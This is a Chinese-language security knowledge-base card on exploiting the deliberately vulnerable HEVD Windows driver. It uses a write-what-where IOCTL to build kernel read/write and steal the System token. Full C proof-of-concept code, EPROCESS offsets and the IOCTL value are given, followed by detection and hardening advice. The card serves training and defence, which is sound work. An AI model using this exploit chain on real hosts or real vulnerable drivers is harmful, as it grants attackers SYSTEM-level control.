---
id: binary-pwn-kernel-hevd-arbitrary-write-what-where-token-steal
title: HEVD 任意写驱动（Write-What-Where）利用：What/Where 指针反转构造任意读写，经句柄表定位 PID 4 EPROCESS 窃取 System Token 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: hevd-write-what-where-arbitrary-rw-token-steal
tags:
- windows
- kernel
- pwn
- driver
- hevd
- arbitrary-write
- arbitrary-read
- ioctl
- method-neither
- eprocess
- token-stealing
- lpe
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1085
  verified_at: '2026-12-12T19:20:35+08:00'
  notes: 已对照原文与15张图核对；IDA case 0x22200B与DriverBuddy/CTL_CODE宏证实文章正文0x220200B为笔误，卡内采用正确值0x22200B；What/Where任意读写、句柄表取PID4 EPROCESS、ActiveProcessLinks/Token偏移与whoami截图一致；目标build 19045.5371属环境版本未设affected_versions
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hevd-arbitrary-write-what-where-token-steal/
draft: false
kb_aliases:
- HEVD ArbitraryWrite
- Write-What-Where 提权
- TriggerArbitraryWrite
- 任意写驱动提权
- 句柄表定位 EPROCESS
- IOCTL 0x22200B
- _WRITE_WHAT_WHERE
---

## 一句话结论

存在任意写缺陷的内核驱动把用户结构体中的 `What`、`Where` 直接当指针执行 `*Where = *What`（METHOD_NEITHER 下驱动直接使用用户态指针、不校验指向）；把两个字段对调即可从同一函数得到任意读原语，再用 `NtQuerySystemInformation(SystemHandleInformation)` 取 PID 4 的 EPROCESS 地址、沿 `ActiveProcessLinks` 找到当前进程，将 System Token 写到当前进程的 Token 字段，新开 cmd 即获得 `NT AUTHORITY\SYSTEM`。

## 原理

- **漏洞点**：`TriggerArbitraryWrite(_WRITE_WHAT_WHERE *UserWriteWhatWhere)` 中 `What = UserWriteWhatWhere->What; Where = UserWriteWhatWhere->Where; *Where = *What;`；结构体只有两个指针字段，均由用户控制，`ProbeForRead` 只校验结构体缓冲本身是否可读，不校验 `What`/`Where` 指向的地址。
- **IOCTL 定位**：该分支对应 `CTL_CODE(FILE_DEVICE_UNKNOWN(0x22), 0x802, METHOD_NEITHER(3), FILE_ANY_ACCESS(0))`，按宏展开 `((0x22) << 16) | ((0) << 14) | ((0x802) << 2) | 3 = 0x22200B`。注意 CTL_CODE 的比特位：DeviceType 在 16-31 位、Access 在 14-15 位、Function 在 2-13 位、Method 在 0-1 位；`0x22200B` 的低 2 位 3 即 METHOD_NEITHER。IDA 中可用 DriverBuddy 插件在 `DispatchDeviceControl` 上 `Ctrl+Alt+F` 解出全部 IOCTL，或按 Function 号（0x800-0x900）批量计算枚举。
- **METHOD_NEITHER 的含义**：I/O 管理器不做输入/输出缓冲捕获（不把用户缓冲复制进内核），派遣函数拿到的是用户态指针；因此只要驱动像本例这样把结构体内指针直接解引用，用户就能让内核按任意地址读写——这是整条链成立的前提（若是 METHOD_BUFFERED 或 METHOD_IN_DIRECT，用户指针会被校验/替换，链不成立）。
- **任意写**：`What = &value`（用户栈上存放待写值的地址）、`Where = addr`（目标内核地址），`*Where = *What` 把 8 字节值写入任意地址。注意 `What` 必须传“值的地址”而不是值本身，否则内核会把 `value` 当指针解引用。
- **任意读（指针反转）**：`What = addr`、`Where = &result`（用户缓冲地址），内核执行 `*(uint64_t*)&result = *(uint64_t*)addr`，即把目标地址的内容写回用户变量；同一个写函数由此变成读原语。
- **定位 PID 4 的 EPROCESS**：`NtQuerySystemInformation(SystemHandleInformation=0x10, buffer, ...)` 返回全系统句柄表（`SYSTEM_HANDLE_INFORMATION`：`HandleCount` + `SYSTEM_HANDLE[]`，每项含 `ProcessId`、`Object` 等）；遍历找 `ProcessId == 4` 的项，其 `Object` 是 System 进程持有的对象指针，取到进程对象（EPROCESS）地址作为遍历起点。注意：首个 PID 4 句柄的 `Object` 不保证一定是进程对象，实战可结合对象类型或先读取 `UniqueProcessId`/`ActiveProcessLinks` 自校验，或改用 `PsInitialSystemProcess` 路线。
- **遍历进程链表找当前进程**：`EPROCESS+ActiveProcessLinks_off` 存 `Flink` 指针，下一页 EPROCESS = `Flink - ActiveProcessLinks_off`；读 `EPROCESS+UniqueProcessId_off` 与 `GetCurrentProcessId()` 比较，沿链表循环直到匹配（回到起点 SYSTEM 即失败）。
- **Token 窃取**：`SystemEprocess + Token_off` 读 8 字节 System Token，写入 `CurrentEprocess + Token_off`；Token 是 `_EX_FAST_REF`（指针 + 低位引用计数），直接整值拷贝在实测环境可用，更稳妥可只替换指针位并保留当前进程的低位引用计数：`new = (system & ~0xF) | (current & 0xF)`。随后 `system("cmd.exe")`，新进程继承被替换后的 System Token。
- **偏移随 Windows 版本变化**：Windows 10 20H1-22H2 / Windows 11 21H2-22H2（build 19041-22621）为 `UniqueProcessId 0x440`、`ActiveProcessLinks 0x448`、`Token 0x4b8`；更老 build（如 18362 为 0x2e8/0x2f0/0x360）需按版本查表。

## 触发条件

- 目标为加载了存在该任意写缺陷驱动（本例为 HEVD 测试驱动，设备名 `\\.\HackysExtremeVulnerableDriver`）的 Windows 主机，驱动可被用户态 `CreateFile` 打开。
- 攻击者具备管理员权限以加载/启动驱动服务（测试驱动通常未签名或测试签名），或驱动已被系统加载。
- 驱动未被 HVCI/内存完整性、易受攻击驱动阻止列表或 WDAC 拦截；内核地址随机化（KASLR）不影响本链（EPROCESS 地址从内核句柄表直接获得，不是静态符号）。
- EPROCESS 偏移与目标 build 匹配（否则读到的不是 PID/Token 字段）。

## 利用步骤

1. 逆向下发 `IRP_MJ_DEVICE_CONTROL` 的派遣函数，找到 `*Where = *What` 型函数与其 case 分支，计算/解析 IOCTL（本例 0x22200B）。
2. 用 `DeviceIoControl` 下发 `{What=&value, Where=addr}` 验证任意写；对调字段验证任意读。
3. `NtQuerySystemInformation(0x10, ...)` 取句柄表，找 `ProcessId==4` 项的 `Object` 作为 System EPROCESS 基址。
4. 从 System EPROCESS 沿 `ActiveProcessLinks`（+0x448）遍历，用 `UniqueProcessId`（+0x440）匹配当前进程。
5. 读 `System+0x4b8` 的 Token，写到 `Current+0x4b8`。
6. 启动 `cmd.exe`，`whoami` 应为 `nt authority\system`。

## PoC

```c
#define ARB_WRITE_IOCTL 0x22200B  // CTL_CODE(FILE_DEVICE_UNKNOWN,0x802,METHOD_NEITHER,FILE_ANY_ACCESS)

typedef struct { ULONG_PTR What; ULONG_PTR Where; } WRITE_WHAT_WHERE;

static void k_write(HANDLE h, uint64_t value, uint64_t addr) {
    WRITE_WHAT_WHERE p = { (ULONG_PTR)&value, (ULONG_PTR)addr };   // What 必须是值的地址
    DWORD r; DeviceIoControl(h, ARB_WRITE_IOCTL, &p, sizeof p, NULL, 0, &r, NULL);
}
static uint64_t k_read(HANDLE h, uint64_t addr) {
    uint64_t out; WRITE_WHAT_WHERE p = { (ULONG_PTR)addr, (ULONG_PTR)&out };  // 对调即读
    DWORD r; DeviceIoControl(h, ARB_WRITE_IOCTL, &p, sizeof p, NULL, 0, &r, NULL);
    return out;
}
```

```c
// 句柄表找 PID 4 的 EPROCESS 基址（NtQuerySystemInformation 需自行声明/GetProcAddress）
PVOID system_base(DWORD pid) {
    ULONG size = 0xffffff; PSYSTEM_HANDLE_INFORMATION b = malloc(size);
    NtQuerySystemInformation(0x10, b, size, NULL);
    PVOID obj = NULL;
    for (ULONG i = 0; i <= b->HandleCount; i++)
        if (b->Handles[i].ProcessId == pid) { obj = b->Handles[i].Object; break; }
    free(b); return obj;
}

int main(void) {
    HANDLE h = CreateFileA("\\\\.\\HacksysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    uint64_t sys = (uint64_t)system_base(4);
    uint64_t cur = sys, pid = GetCurrentProcessId(), t;
    do {                                   // 沿 ActiveProcessLinks 找当前进程
        cur = k_read(h, cur + 0x448) - 0x448;
        t = k_read(h, cur + 0x440);
    } while (t != pid && cur != sys);
    uint64_t token = k_read(h, sys + 0x4b8);      // System Token
    k_write(h, token, cur + 0x4b8);               // 覆盖当前进程 Token
    system("cmd.exe");                            // whoami -> nt authority\system
}
```

说明：偏移按 Windows 10 20H1+（0x440/0x448/0x4b8）；`system_base` 取 PID 4 首个句柄的 Object，实战建议校验对象确为进程（或在遍历中校验 PID）。

## 变体与关联

- 同一任意读写原语的现实化载体：[[pentest-privilege-escalation-byovd-rtcore64-arbitrary-rw-token-steal]]（带签名漏洞驱动 BYOVD，IOCTL 读写内核地址，token 窃取细节含引用计数保留）。
- Token 窃取本身：[[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]]、[[binary-pwn-kernel-windows-sep-token-privileges-enable-all]]（拿到 System Token 后开启全部特权）。
- HEVD 其它漏洞类：[[binary-pwn-kernel-hevd-win7-x86-stack-overflow-ret2usr-token-steal]]、[[binary-pwn-kernel-hevd-win7-x64-stack-overflow-ret2usr-return-restore]]、[[binary-pwn-kernel-hevd-nonpaged-pool-uaf-fake-object-callback]]。
- 变体：EPROCESS 起点可改用 `PsInitialSystemProcess`（`EnumDeviceDrivers` 取 ntoskrnl 基址 + 本地映射取 RVA）；任意写可改为写 `_SEP_TOKEN_PRIVILEGES` 或回调表；若驱动改用 METHOD_BUFFERED，用户态指针被内核缓冲替换，本链不成立。

## 检测与防御

- 检测：驱动加载/服务创建事件中出现 `\Device\HackysExtremeVulnerableDriver` 等测试/未知驱动；进程以 `SeLoadDriverPrivilege` 加载驱动；短时间内 `DeviceIoControl` 高频访问同一设备句柄；EDR 监控 `EPROCESS.Token` 指针被改写（跨进程 Token 指向同一 TOKEN 对象）。
- 防御：生产机禁止加载未签名/测试签名驱动，启用 HVCI/内存完整性、Microsoft 易受攻击驱动阻止列表与 WDAC 驱动规则；移除 HEVD 等测试驱动；限制本地管理员权限；内核完整性监控与驱动签名强校验。
- 加固：对驱动派遣函数做输入缓冲捕获（METHOD_BUFFERED/`ProbeForWrite` + `AccessCheck`），校验用户指针范围与调用者权限，绝不直接解引用用户提供的地址。
